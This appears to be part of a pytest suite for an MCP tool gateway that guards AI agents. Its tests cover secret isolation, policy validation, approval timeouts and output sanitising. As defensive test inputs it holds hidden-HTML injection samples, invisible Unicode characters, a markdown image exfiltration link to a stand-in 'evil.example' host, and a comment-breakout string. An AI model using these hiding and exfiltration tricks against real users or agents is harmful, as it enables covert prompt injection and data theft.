    """, tools=[{"description": "no name"}, 5, {"name": "echo", "inputSchema": {"type": "object", "properties": {}}}],
        timeout=40)
    assert res["tools"] == ["s.echo"]


def test_f7_a_non_object_result_from_the_upstream_is_an_error_not_a_crash():
    gw = make_gateway_for_filter()
    from mcpwarden_gate.policy import derive
    info = derive("internal", {"name": "t"}, None, "s.t")
    for bad in ({"content": "x"}, {"content": [5, "x", None]}, {"content": [{"type": "text"}]}):
        out = gw._filter_result(info, bad)
        assert isinstance(out, dict)


def make_gateway_for_filter() -> Gateway:
    return Gateway(Policy.load(ROOT / "gateway.toml"), "assistant", stdin=io.StringIO(), stdout=io.StringIO(),
                   audit=Audit(None))


class Interactive:
    """The gateway as a child process on pipes, for tests that must not close stdin."""

    def __init__(self, p: Path, env_extra=None):
        self.proc = subprocess.Popen([sys.executable, "-m", "mcpwarden_gate", "run", "--policy", str(p), "--profile", "p"],
                                     stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                                     text=True, encoding="utf-8", env=child_env(env_extra))
        self.q: queue.Queue = queue.Queue()
        threading.Thread(target=self._pump, daemon=True).start()

    def _pump(self):
        for line in self.proc.stdout:
            self.q.put(json.loads(line))
        self.q.put(None)

    def send(self, line: str):
        self.proc.stdin.write(line + "\n")
        self.proc.stdin.flush()

    def get(self, timeout: float):
        try:
            return self.q.get(timeout=timeout)
        except queue.Empty:
            return "timeout"

    def close(self):
        self.proc.kill()
        self.proc.wait()


def test_f7_an_unanswered_approval_prompt_times_out_as_a_denial(tmp_path):
    p = locked_policy(tmp_path, gw_extra="approval_timeout = 1", labels='"U", "D"')
    g = Interactive(p)
    try:
        g.send(rpc(1, "initialize", {"protocolVersion": "2025-11-25", "capabilities": {"elicitation": {}}}))
        assert g.get(20)["id"] == 1
        g.send(rpc(2, "tools/call", {"name": "s.del", "arguments": {}}))
        ask = g.get(20)
        assert ask != "timeout" and ask.get("method") == "elicitation/create"
        answer = g.get(15)                       # the client never answers
        assert answer != "timeout", "the gateway waits forever for an answer"
        assert answer["id"] == 2 and answer["result"]["isError"]
        g.send(rpc(3, "ping"))
        assert g.get(15)["id"] == 3
    finally:
        g.close()


def test_f7_a_lone_surrogate_from_the_upstream_does_not_crash_the_output():
    raw = io.BytesIO()
    out = io.TextIOWrapper(raw, encoding="utf-8")          # strict, like a real stdout
    gw = Gateway(Policy.load(ROOT / "gateway.toml"), "assistant", stdin=io.StringIO(), stdout=out, audit=Audit(None))
    gw._send({"jsonrpc": "2.0", "id": 1, "result": {"content": [{"type": "text", "text": "a\ud800b"}]}})
    out.flush()
    assert json.loads(raw.getvalue().decode("utf-8"))["result"]["content"][0]["text"] == "a\ud800b"


def test_f7_an_upstream_line_beyond_the_limit_fails_the_call_instead_of_hanging(tmp_path):
    from mcpwarden_gate.stdio import MAX_RESULT_CHARS
    res = _upstream_scenario(tmp_path, "hugeline", """
        gw.handle("initialize", {})
        t = time.time()
        r = gw.handle("tools/call", {"name": "s.echo", "arguments": {}})
        out["err"] = bool(r.get("isError")); out["t"] = time.time() - t
    """, extra={"FAKE_N": str(MAX_RESULT_CHARS + 500_000)}, timeout=60)
    assert res["err"] and res["t"] < 10


# --------------------------------------------------------------------------- 7a: environment of upstream servers

def _env_call(tmp_path, monkeypatch, **kw):
    monkeypatch.setenv("MY_SECRET", "hunter2")
    p = locked_policy(tmp_path, mode="envdump", trust="third_party", **kw)
    gw = make_gateway(p)
    try:
        gw.handle("initialize", {})
        r = call(gw, "s.echo", {"text": "x"})
        return text_of(r)
    finally:
        gw.close()


def test_f7a_an_upstream_does_not_inherit_the_gateways_secrets(tmp_path, monkeypatch):
    text = _env_call(tmp_path, monkeypatch, tool_cfg="")
    assert "hunter2" not in text and "SECRET=unset" in text and "PATH=yes" in text


def test_f7a_names_in_env_passthrough_are_handed_on(tmp_path, monkeypatch):
    text = _env_call(tmp_path, monkeypatch, tool_cfg="", server_extra='env_passthrough = ["MY_SECRET"]')
    assert "SECRET=hunter2" in text


def test_f7a_declared_env_is_handed_on(tmp_path, monkeypatch):
    text = _env_call(tmp_path, monkeypatch, tool_cfg="", env_extra={"MY_SECRET": "declared"})
    assert "SECRET=declared" in text


def test_f7a_passthrough_is_pinned_with_the_command(tmp_path):
    from mcpwarden_gate.pinning import command_fingerprint
    assert command_fingerprint(["a"], {}, ["X"]) != command_fingerprint(["a"], {}, [])
    assert command_fingerprint(["a"], {}, []) == command_fingerprint(["a"], {})


# --------------------------------------------------------------------------- 8: policy typos

GOOD = """
[gateway]
owner = "o@x.example"
egress_allow = ["x.example"]
[servers.s]
command = ["python"]
trust = "internal"
[servers.s.tools.t]
effect = "communication"
recipient_args = ["to"]
[profiles.p]
allow = ["s.t"]
[controls]
egress = true
"""


def load(tmp_path, text: str) -> Policy:
    f = tmp_path / "p.toml"
    f.write_text(text)
    return Policy.load(f)


def test_f8_the_good_policy_loads(tmp_path):
    assert load(tmp_path, GOOD).servers["s"].tools["t"].recipient_args == ["to"]


BAD_EDITS = {
    "tool key typo": ('recipient_args = ["to"]', 'recipient_arg = ["to"]', "recipient_arg"),
    "effect typo": ('effect = "communication"', 'effct = "communication"', "effct"),
    "owner_reply typo": ('recipient_args = ["to"]', 'recipient_args = ["to"]\nowner_reply_okk = true', "owner_reply_okk"),
    "gateway typo": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_call = 3', "max_call"),
    "egress typo": ('egress_allow = ["x.example"]', 'egres_allow = ["x.example"]', "egres_allow"),
    "profile typo": ('allow = ["s.t"]', 'alow = ["s.t"]', "alow"),
    "server typo": ('trust = "internal"', 'trus = "internal"', "trus"),
    "controls typo": ("egress = true", "egres = true", "egres"),
    "section typo": ("[controls]", "[contols]", "contols"),
    "labels lowercase": ('effect = "communication"', 'effect = "communication"\nlabels = ["u", "d"]', "label"),
    "labels string": ('effect = "communication"', 'effect = "communication"\nlabels = "UD"', "labels"),
    "initial labels": ('owner = "o@x.example"', 'owner = "o@x.example"\ninitial_labels = ["d"]', "initial_labels"),
    "recipient_args string": ('recipient_args = ["to"]', 'recipient_args = "to"', "recipient_args"),
    "egress string": ("egress = true", 'egress = "false"', "egress"),
    "flow int": ("egress = true", "flow = 0", "flow"),
    "pinning string": ("egress = true", 'pinning = "yes"', "pinning"),
    "approval value": ("egress = true", 'approval = "maybe"', "approval"),
    "negative": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_calls = -1', "max_calls"),
    "float": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_calls = 1.5', "max_calls"),
    "bool as int": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_calls = true', "max_calls"),
    "string as int": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_calls = "5"', "max_calls"),
    "trust value": ('trust = "internal"', 'trust = "intrenal"', "trust"),
    "command string": ('command = ["python"]', 'command = "python"', "command"),
    "env not strings": ('command = ["python"]', 'command = ["python"]\nenv = { A = 1 }', "env"),
    "egress_allow string": ('egress_allow = ["x.example"]', 'egress_allow = "x.example"', "egress_allow"),
    "allow string": ('allow = ["s.t"]', 'allow = "s.t"', "allow"),
    "owner type": ('owner = "o@x.example"', "owner = 5", "owner"),
    "max_rejected": ('owner = "o@x.example"', 'owner = "o@x.example"\nmax_rejected = -3', "max_rejected"),
    "approval_timeout": ('owner = "o@x.example"', 'owner = "o@x.example"\napproval_timeout = "soon"', "approval_timeout"),
    "env_passthrough": ('command = ["python"]', 'command = ["python"]\nenv_passthrough = "HOME"', "env_passthrough"),
}


@pytest.mark.parametrize("case", sorted(BAD_EDITS))
def test_f8_a_typo_or_wrong_type_is_an_error_not_a_silent_default(tmp_path, case):
    old, new, word = BAD_EDITS[case]
    assert old in GOOD
    with pytest.raises(ValueError, match=word):
        load(tmp_path, GOOD.replace(old, new, 1))


def test_f8_the_error_says_what_was_probably_meant(tmp_path):
    with pytest.raises(ValueError, match="did you mean 'recipient_args'"):
        load(tmp_path, GOOD.replace('recipient_args = ["to"]', 'recipient_arg = ["to"]'))


def test_f8_valid_variations_still_load(tmp_path):
    pol = load(tmp_path, GOOD.replace('effect = "communication"', 'effect = "communication"\nlabels = ["U", "D"]')
               .replace('owner = "o@x.example"', 'owner = "o@x.example"\nmax_calls = 0\nmax_rejected = 3\napproval_timeout = 5\n'
                        'initial_labels = []').replace("egress = true", 'approval = "stamp"\nflow = false'))
    assert pol.servers["s"].tools["t"].labels == {"U", "D"} and pol.max_calls == 0 and pol.initial_labels == set()
    assert pol.max_rejected == 3 and pol.approval_timeout == 5 and pol.controls.approval == "stamp"


def test_f8_defaults_for_the_new_settings(tmp_path):
    pol = load(tmp_path, GOOD)
    assert pol.max_rejected == 200 and pol.approval_timeout == 300 and pol.servers["s"].env_passthrough == []


def test_f8_review_warns_about_entries_without_a_tool(tmp_path):
    cfg = BASE_TOOL_CFG + '\n[servers.s.tools.ghost]\neffect = "none"\n'
    p = locked_policy(tmp_path, tool_cfg=cfg, allow=("s.echo", "s.ghost2"))
    rc, out = run_cli("review", "--policy", str(p))
    warnings = [l for l in out.splitlines() if "warning" in l.lower()]
    assert any("ghost" in l and "no such tool" in l for l in warnings), out
    assert any("ghost2" in l for l in warnings), out


# --------------------------------------------------------------------------- 9: policygen

def _policy_for_roundtrip(tmp_path):
    cfg = '''
[servers.s.tools."fetch.page"]
effect = "communication"
labels = ["U"]
recipient_args = ["url"]
[servers.s.tools.echo]
effect = "none"
'''
    f = write_policy(tmp_path, tool_cfg=cfg, allow=("s.fetch.page", "s.echo"))
    return Policy.load(f)


def _comparable(pol: Policy) -> dict:
    return {
        "servers": {n: {"command": s.command, "trust": s.trust, "env": s.env,
                        "tools": {t: (tp.effect, tp.labels, tp.recipient_args, tp.owner_reply_ok) for t, tp in s.tools.items()}}
                    for n, s in pol.servers.items()},
        "profiles": pol.profiles, "egress": pol.egress_allow, "owner": pol.owner, "initial": pol.initial_labels,
        "controls": pol.controls, "max": (pol.max_calls, pol.max_calls_per_tool),
    }


def test_f9_a_tool_name_with_a_dot_survives_export_and_load(tmp_path):
    from mcpwarden_gate.policygen import policy_to_toml
    pol = _policy_for_roundtrip(tmp_path)
    assert "fetch.page" in pol.servers["s"].tools
    out = tmp_path / "out.toml"
    out.write_text(policy_to_toml(pol))
    assert _comparable(Policy.load(out)) == _comparable(pol)


def test_f9_strings_with_control_characters_round_trip(tmp_path):
    from mcpwarden_gate.policygen import policy_to_toml
    pol = _policy_for_roundtrip(tmp_path)
    nasty = ['a\nb = "x"', "tab\there", "q\"uote", "back\\slash", "sep x", "nul\x00x", "del\x7fx", "\x1b[31m",
             "unié\U0001F600", "[bracket]", "line\r\nbreak"]
    pol.profiles["p"] = set(nasty) | pol.profiles["p"]
    pol.profiles["my profile.x"] = {"s.echo"}
    pol.egress_allow = nasty
    pol.owner = 'o"wner\n[x]'
    out = tmp_path / "out.toml"
    out.write_text(policy_to_toml(pol))
    again = Policy.load(out)
    assert again.profiles == pol.profiles and again.egress_allow == [d.lower() for d in nasty]
    assert again.owner == pol.owner


def test_f9_the_default_trust_of_a_derived_policy_is_third_party():
    from mcpwarden_gate.policygen import derive_policy
    pol = derive_policy([{"tool": "web.fetch", "args": {"url": "https://a.example/x"}}], {})
    assert pol.servers["web"].trust == "third_party"
    pol = derive_policy([{"tool": "web.fetch", "args": {}}, {"tool": "web.other", "args": {}}],
                        {"web.fetch": {"trust": "internal"}})
    assert pol.servers["web"].trust == "third_party"       # one tool without a claim: the weakest wins
    pol = derive_policy([{"tool": "web.fetch", "args": {}}], {"web.fetch": {"trust": "internal"}})
    assert pol.servers["web"].trust == "internal"


def test_f9_derive_lists_the_hosts_it_took_from_the_traces(tmp_path):
    traces = tmp_path / "t.json"
    traces.write_text(json.dumps([{"tool": "web.fetch", "args": {"url": "https://api.partner.example/x"}}]))
    out = tmp_path / "derived.toml"
    rc, _ = run_cli("derive", "--traces", str(traces), "--out", str(out))
    text = out.read_text()
    header = [l for l in text.splitlines() if l.startswith("#")]
    assert any("egress_allow" in l and "api.partner.example" in l and "review" in l.lower() for l in header)
    assert Policy.load(out).egress_allow == ["api.partner.example"]


def test_f9_comment_text_cannot_break_out_of_the_comment(tmp_path):
    from mcpwarden_gate.policygen import policy_to_toml
    pol = _policy_for_roundtrip(tmp_path)
    text = policy_to_toml(pol, trace_hosts=["a.example\nevil = true", "b c"])
    out = tmp_path / "o.toml"
    out.write_text(text)
    Policy.load(out)
    assert not any(l.startswith("evil") for l in text.splitlines())


# --------------------------------------------------------------------------- 10: approval queue

def test_f10_queue_ids_do_not_collide_and_frame_fields_cannot_be_set_by_the_caller(tmp_path):
    from mcpwarden_gate.approve import PendingQueue
    q = PendingQueue(tmp_path / "q.jsonl")
    ids = {q.add({"tool": "mail.send_email", "args": {"to": "a@b.example"}}) for _ in range(3000)}
    assert len(ids) == 3000
    forged = q.add({"tool": "t", "id": "mine", "status": "approved", "created": 1})
    assert forged != "mine"
    rows = [json.loads(l) for l in (tmp_path / "q.jsonl").read_text().splitlines()]
    assert rows[-1]["status"] == "pending" and rows[-1]["id"] == forged and rows[-1]["created"] > 1_000_000_000
    assert len(q.pending()) == 3001


def test_f10_decisions_are_marked_unsigned_and_the_docs_say_so(tmp_path):
    from mcpwarden_gate.approve import PendingQueue
    q = PendingQueue(tmp_path / "q.jsonl")
    i = q.add({"tool": "t"})
    q.decide(i, True)
    last = json.loads((tmp_path / "q.jsonl").read_text().splitlines()[-1])
    assert last["signed"] is False and last["status"] == "approved"
    assert "unsigned" in PendingQueue.__doc__.lower()
    claims = (PendingQueue.__doc__ + PendingQueue.decide.__doc__ + (cli.approve.__doc__ or "")).lower()
    assert not re.search(r"(?<!un)signed decision", claims)
    assert "not connected to the gateway" in (ROOT / "README.md").read_text()


def test_f10_a_damaged_queue_line_does_not_break_the_queue(tmp_path):
    from mcpwarden_gate.approve import PendingQueue
    q = PendingQueue(tmp_path / "q.jsonl")
    q.add({"tool": "t"})
    with (tmp_path / "q.jsonl").open("a") as f:
        f.write("not json\n{\"id\": 5}\n[1]\n")
    assert len(q.pending()) == 1


# --------------------------------------------------------------------------- 11: smaller findings

INVISIBLES = "‎ ‏ ؜ ­ ͏ ︀ ️ \U000e0100 \U000e01ef ⁢ ⁣ ⁤ ㅤ ⠀ ᠎".split()


@pytest.mark.parametrize("ch", INVISIBLES)
def test_f11a_invisible_characters_are_removed(ch):
    out, removed = clean(f"ig{ch}nore")
    assert out == "ignore" and removed


HIDDEN = [
    '<div style="display:none"><div>inner</div>SECRET</div>', '<p hidden>SECRET</p>', '<p style=display:none>SECRET</p>',
    '<p style="position:absolute;left:-9999px">SECRET</p>', '<p style="font-size:1px">SECRET</p>',
    '<script>SECRET</script>', 'before <!-- SECRET', '<span style="font-size: 0.5px">SECRET</span>',
    '<style>.x{} SECRET</style>', '<div style="display:none">SECRET', '<P STYLE="DISPLAY:NONE">SECRET</P>',
    '<div style="display:none"><div style="color:red">a</div><span>SECRET</span></div>',
    "<span style='color:#FFFFFF'>SECRET</span>", '<div hidden="">SECRET</div>',
]


@pytest.mark.parametrize("html", HIDDEN)
def test_f11b_hidden_content_is_removed(html):
    out, removed = clean("visible " + html + " tail")
    assert "SECRET" not in out and "visible" in out and removed


def test_f11b_visible_markup_keeps_its_text():
    out, _ = clean('<p>visible <b>bold</b></p><div style="color:red">red</div>')
    assert out == "visible boldred"


def test_f11c_sender_addresses_in_angle_brackets_survive():
    out, _ = clean("From: Bob <bob@x.example>\nTo: <ann@y.example>")
    assert "bob@x.example" in out and "ann@y.example" in out and "<" not in out
    out, _ = clean("a <b>bold</b> <https://x.example/y> c")
    assert out == "a bold  c"


def test_f11d_meta_and_extra_fields_of_a_result_are_cleaned_like_content():
    from mcpwarden_gate.policy import derive
    gw = make_gateway_for_filter()
    info = derive("third_party", {"name": "t"}, None, "weather.t")
    out = gw._filter_result(info, {"content": [], "_meta": {"note": '<div style="display:none">SECRET</div> ![a](https://evil.example/a)'},
                                   "extra": "x<!-- SECRET -->y", "isError": False})
    blob = json.dumps(out)
    assert "SECRET" not in blob and "evil.example/" not in blob and out["isError"] is False


def test_f11e_rejected_calls_have_their_own_counter_and_lock_the_session(tmp_path):
    p = locked_policy(tmp_path, gw_extra="max_rejected = 5")
    audit = Audit(None)
    gw = make_gateway(p, audit=audit)
    try:
        gw.handle("initialize", {})
        for i in range(30):
            call(gw, "s.nothing%d" % i, {})
        unknown = [e for e in audit.events if e["event"] == "call_unknown"]
        assert len(unknown) <= 6
        lock = [e for e in audit.events if e.get("control") == "circuit_breaker"]
        assert len(lock) == 1 and "rejected" in lock[0]["reason"]
        r = call(gw, "s.echo", {"text": "hi"})
        assert r["isError"] and "locked" in text_of(r).lower()
        assert not upstream_calls(tmp_path)
        assert len(audit.events) < 15
    finally:
        gw.close()


def test_f11e_blocked_calls_count_too(tmp_path):
    p = locked_policy(tmp_path, gw_extra="max_rejected = 4")
    audit = Audit(None)
    gw = make_gateway(p, audit=audit)
    try:
        gw.handle("initialize", {})
        for _ in range(20):
            call(gw, "s.mail2", {"to": "x@evil.example"})
        assert len([e for e in audit.events if e["event"] == "call_blocked"]) <= 6
        assert call(gw, "s.echo", {})["isError"]
    finally:
        gw.close()


def test_f11f_names_in_the_audit_are_plain_or_hashed():
    a = Audit(None)
    a.log("call_blocked", tool="s.t", args={"ok_name": 1, "bad\nname": 2, "x" * 70: 3, "ünï": 4, "a b": 5, "ok:1.x-y": 6})
    names = a.events[-1]["arg_names"]
    assert "ok_name" in names and "ok:1.x-y" in names
    assert sum(n.startswith("sha256:") and len(n) == 7 + 12 for n in names) == 4
    assert not any("\n" in n or len(n) > 64 for n in names)


def test_f11f_unknown_tool_names_are_plain_or_hashed(tmp_path):
    audit = Audit(None)
    gw = Gateway(Policy.load(ROOT / "gateway.toml"), "assistant", stdin=io.StringIO(), stdout=io.StringIO(), audit=audit)
    gw.call({"name": "evil\nname\x1b[31m", "arguments": {}}, False)
    gw.call({"name": "mail.nothing", "arguments": {}}, False)
    a, b = [e for e in audit.events if e["event"] == "call_unknown"]
    assert re.fullmatch(r"sha256:[0-9a-f]{12}", a["tool"]) and b["tool"] == "mail.nothing"


def test_f11g_f11h_documentation_states_its_limits():
    readme = (ROOT / "README.md").read_text()
    assert "About 880 lines" not in readme and not re.search(r"\b\d+ tests\b", readme)
    spec = (ROOT / "docs" / "SPEC-base-hardening.md").read_text()
    assert "args_sha256" in spec and "unsalted" in spec.lower()
    assert "script" in spec.lower() and "fingerprint" in spec.lower()
